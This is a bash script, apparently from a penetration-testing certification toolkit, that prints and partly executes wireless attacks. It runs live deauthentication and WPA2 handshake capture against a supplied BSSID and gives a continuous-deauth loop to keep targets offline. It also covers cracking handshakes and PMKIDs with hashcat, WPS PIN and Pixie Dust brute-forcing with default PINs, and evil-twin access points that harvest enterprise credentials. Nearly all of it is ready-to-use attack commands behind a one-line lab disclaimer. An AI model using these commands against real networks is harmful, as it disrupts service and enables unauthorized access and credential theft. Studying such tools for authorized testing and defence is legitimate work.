#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Wireless Attack Helper
#
# Usage:
#   ./wireless_enum.sh <INTERFACE> [MODE]
#
# Modes:
#   scan       Discover wireless networks
#   capture    WPA2 handshake capture
#   crack      Crack captured handshake
#   wps        WPS PIN / Pixie attack
#   pmkid      PMKID attack (no client needed)
#   deauth     Deauth clients to force handshake
#   all        Full reference
#
# Example:
#   ./wireless_enum.sh wlan0 scan
#   ./wireless_enum.sh wlan0 capture TARGET_BSSID TARGET_CH
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

IFACE="${1:-wlan0}"
MODE="${2:-all}"
TARGET_BSSID="${3:-}"
TARGET_CH="${4:-}"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║           WIRELESS ATTACK HELPER                        ║"
echo "║  WPA2 | WPS | PMKID | Evil Twin | Deauth               ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Interface : $IFACE"
echo "Mode      : $MODE"
echo

# ─────────────────────────────────────────────
# Monitor mode setup
# ─────────────────────────────────────────────
setup_monitor() {
    label "MONITOR MODE SETUP"
    echo -e "${GREEN}Enable monitor mode:${NC}"
    echo "  sudo ip link set $IFACE down"
    echo "  sudo iwconfig $IFACE mode monitor"
    echo "  sudo ip link set $IFACE up"
    echo "  # Or with airmon-ng:"
    echo "  sudo airmon-ng check kill"
    echo "  sudo airmon-ng start $IFACE"
    echo "  # Interface becomes: ${IFACE}mon or wlan0mon"
    echo
    echo -e "${GREEN}Disable monitor mode (restore):${NC}"
    echo "  sudo airmon-ng stop ${IFACE}mon"
    echo "  sudo service NetworkManager restart"
}

# ─────────────────────────────────────────────
# Wireless Scanning
# ─────────────────────────────────────────────
do_scan() {
    label "WIRELESS NETWORK DISCOVERY"

    echo -e "${GREEN}[1] airodump-ng scan:${NC}"
    echo "  sudo airodump-ng ${IFACE}mon"
    echo "  sudo airodump-ng ${IFACE}mon --band abg  # 2.4GHz + 5GHz"
    echo
    echo -e "${GREEN}[2] Quick scan with iw:${NC}"
    echo "  sudo iw dev $IFACE scan | grep -E 'SSID|signal|freq|capability'"
    echo
    echo -e "${GREEN}[3] Wash — find WPS-enabled APs:${NC}"
    echo "  sudo wash -i ${IFACE}mon"
    echo
    echo -e "${GREEN}[4] Passive scan with Kismet:${NC}"
    echo "  sudo kismet -c $IFACE --no-ncurses"

    if command -v airodump-ng >/dev/null 2>&1; then
        info "Running live scan (30 seconds)..."
        warn "Ensure interface is in monitor mode first!"
        timeout 30 sudo airodump-ng "${IFACE}mon" 2>/dev/null || \
        timeout 30 sudo airodump-ng "$IFACE" 2>/dev/null || \
            warn "airodump-ng failed — put interface in monitor mode."
    else
        warn "aircrack-ng suite not found: sudo apt install aircrack-ng"
    fi
}

# ─────────────────────────────────────────────
# WPA2 Handshake Capture
# ─────────────────────────────────────────────
do_capture() {
    label "WPA2 HANDSHAKE CAPTURE"

    if [[ -z "$TARGET_BSSID" || -z "$TARGET_CH" ]]; then
        warn "No target specified. Usage: $0 $IFACE capture <BSSID> <CHANNEL>"
        echo "  Example: $0 wlan0 capture AA:BB:CC:DD:EE:FF 6"
        echo
    fi

    BSSID="${TARGET_BSSID:-AA:BB:CC:DD:EE:FF}"
    CH="${TARGET_CH:-6}"
    OUT_FILE="/tmp/wpa_capture_$(date +%s)"

    echo -e "${GREEN}[1] Target-focused capture:${NC}"
    echo "  sudo airodump-ng -c $CH --bssid $BSSID -w $OUT_FILE ${IFACE}mon"
    echo
    echo -e "${GREEN}[2] While capturing — force handshake via deauth:${NC}"
    echo "  # In new terminal:"
    echo "  sudo aireplay-ng --deauth 10 -a $BSSID ${IFACE}mon"
    echo "  # Watch for: 'WPA handshake: $BSSID' in airodump output"
    echo
    echo -e "${GREEN}[3] Check capture:${NC}"
    echo "  aircrack-ng ${OUT_FILE}.cap  # shows if handshake captured"
    echo

    if [[ -n "$TARGET_BSSID" && -n "$TARGET_CH" ]]; then
        info "Starting capture (Ctrl+C when you see WPA handshake)..."
        sudo airodump-ng -c "$TARGET_CH" --bssid "$TARGET_BSSID" \
            -w "/tmp/cpent_wpa_$(date +%s)" "${IFACE}mon" 2>/dev/null || \
            sudo airodump-ng -c "$TARGET_CH" --bssid "$TARGET_BSSID" \
            -w "/tmp/cpent_wpa_$(date +%s)" "$IFACE" 2>/dev/null || \
            warn "Capture failed — check monitor mode."
    fi
}

# ─────────────────────────────────────────────
# Deauth Attack
# ─────────────────────────────────────────────
do_deauth() {
    label "DEAUTHENTICATION ATTACK"
    BSSID="${TARGET_BSSID:-AA:BB:CC:DD:EE:FF}"

    echo -e "${GREEN}[1] Deauth all clients (broadcast):${NC}"
    echo "  sudo aireplay-ng --deauth 50 -a $BSSID ${IFACE}mon"
    echo
    echo -e "${GREEN}[2] Deauth specific client:${NC}"
    echo "  sudo aireplay-ng --deauth 50 -a $BSSID -c <CLIENT_MAC> ${IFACE}mon"
    echo
    echo -e "${GREEN}[3] Continuous deauth (keep target offline):${NC}"
    echo "  while true; do sudo aireplay-ng --deauth 5 -a $BSSID ${IFACE}mon; sleep 1; done"

    if [[ -n "$TARGET_BSSID" ]]; then
        info "Running deauth (10 packets)..."
        sudo aireplay-ng --deauth 10 -a "$TARGET_BSSID" "${IFACE}mon" 2>/dev/null || \
            warn "Deauth failed — check monitor mode."
    fi
}

# ─────────────────────────────────────────────
# Crack Handshake
# ─────────────────────────────────────────────
do_crack() {
    label "CRACK WPA2 HANDSHAKE"
    echo -e "${GREEN}[1] aircrack-ng (CPU):${NC}"
    echo "  aircrack-ng /tmp/*.cap -w /usr/share/wordlists/rockyou.txt"
    echo
    echo -e "${GREEN}[2] hashcat (GPU — MUCH faster):${NC}"
    echo "  # Convert cap → hccapx:"
    echo "  hcxtools/hcxpcapngtool -o hash.hc22000 /tmp/*.cap"
    echo "  hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt"
    echo
    echo "  # Old format:"
    echo "  cap2hccapx /tmp/*.cap hash.hccapx"
    echo "  hashcat -m 2500 hash.hccapx /usr/share/wordlists/rockyou.txt"
    echo
    echo -e "${GREEN}[3] With rules:${NC}"
    echo "  hashcat -m 22000 hash.hc22000 rockyou.txt -r /usr/share/hashcat/rules/best64.rule"
    echo
    echo -e "${GREEN}[4] Online databases (if legal):${NC}"
    echo "  https://wpa-sec.stanev.org  (submit PMKID/cap for cracking)"
}

# ─────────────────────────────────────────────
# PMKID Attack (no client needed)
# ─────────────────────────────────────────────
do_pmkid() {
    label "PMKID ATTACK (Clientless WPA2 Crack)"
    info "Doesn't require client deauth — attack the AP directly!"
    echo
    echo -e "${GREEN}[1] Capture PMKID with hcxdumptool:${NC}"
    echo "  sudo hcxdumptool -i ${IFACE}mon -o pmkid.pcapng --enable_status=3"
    echo "  # Target specific AP:"
    echo "  echo '${TARGET_BSSID:-AABBCCDDEEFF}' | tr -d ':' > target.txt"
    echo "  sudo hcxdumptool -i ${IFACE}mon -o pmkid.pcapng --filterlist_ap=target.txt --enable_status=3"
    echo
    echo -e "${GREEN}[2] Convert to hashcat format:${NC}"
    echo "  hcxpcapngtool pmkid.pcapng -o hash.hc22000"
    echo
    echo -e "${GREEN}[3] Crack:${NC}"
    echo "  hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt"
    echo
    warn "PMKID is supported on most modern APs (most since 2018 WPA2 implementations)"
}

# ─────────────────────────────────────────────
# WPS Attack
# ─────────────────────────────────────────────
do_wps() {
    label "WPS ATTACK (PIN Bruteforce + Pixie Dust)"

    echo -e "${GREEN}[1] Scan for WPS-enabled APs:${NC}"
    echo "  sudo wash -i ${IFACE}mon"
    echo
    echo -e "${GREEN}[2] Pixie Dust attack (instant for vulnerable APs):${NC}"
    echo "  sudo reaver -i ${IFACE}mon -b $BSSID -vvv --pixie-dust"
    echo "  sudo bully ${IFACE}mon -b $BSSID -d -v 3  # bully alternative"
    echo
    echo -e "${GREEN}[3] WPS PIN bruteforce (8-digit, ~11000 guesses):${NC}"
    echo "  sudo reaver -i ${IFACE}mon -b $BSSID -vvv"
    echo "  # Slow: 4-10 hours typically"
    echo
    echo -e "${GREEN}[4] Known WPS PINs (manufacturer defaults):${NC}"
    echo "  # Try these PINs first:"
    echo "  12345670 | 00000000 | 11111111 | 20172517 | 62243628"
    echo "  # Tools: oneshot.py (faster Pixie)"
    echo "  python3 oneshot.py -i ${IFACE}mon -b $BSSID -K  # Pixie"
    echo "  python3 oneshot.py -i ${IFACE}mon -b $BSSID -P 12345670  # specific PIN"
}

# ─────────────────────────────────────────────
# Evil Twin
# ─────────────────────────────────────────────
show_evil_twin() {
    label "EVIL TWIN AP"
    echo -e "${GREEN}With airbase-ng + DHCP:${NC}"
    echo "  # Create fake AP:"
    echo "  sudo airbase-ng -e 'TargetSSID' -c 6 ${IFACE}mon -v"
    echo "  # Set up DHCP + DNS on at0 interface:"
    echo "  sudo ifconfig at0 10.0.0.1 netmask 255.255.255.0"
    echo "  sudo dnsmasq --no-daemon --interface=at0 --dhcp-range=10.0.0.2,10.0.0.254"
    echo
    echo -e "${GREEN}With bettercap (easier):${NC}"
    echo "  sudo bettercap -iface $IFACE -eval 'wifi.recon on; wifi.ap on'"
    echo
    echo -e "${GREEN}With hostapd-wpe (WPA Enterprise attack):${NC}"
    echo "  # Captures MSCHAPv2 credentials from 802.1X clients"
    echo "  sudo hostapd-wpe hostapd-wpe.conf"
    echo "  # Crack captured hash:"
    echo "  asleap -C <challenge> -R <response> -W rockyou.txt"
}

# ─────────────────────────────────────────────
# Dispatch
# ─────────────────────────────────────────────
setup_monitor

case "${MODE,,}" in
    scan)     do_scan ;;
    capture)  do_capture ;;
    deauth)   do_deauth ;;
    crack)    do_crack ;;
    pmkid)    do_pmkid ;;
    wps)      do_wps ;;
    evil|twin) show_evil_twin ;;
    all)
        do_scan
        do_capture
        do_deauth
        do_crack
        do_pmkid
        do_wps
        show_evil_twin
        ;;
    *)
        echo "Usage: $0 <INTERFACE> [scan|capture|deauth|crack|pmkid|wps|evil|all]"
        exit 1
        ;;
esac

echo
ok "Wireless attack helper complete."
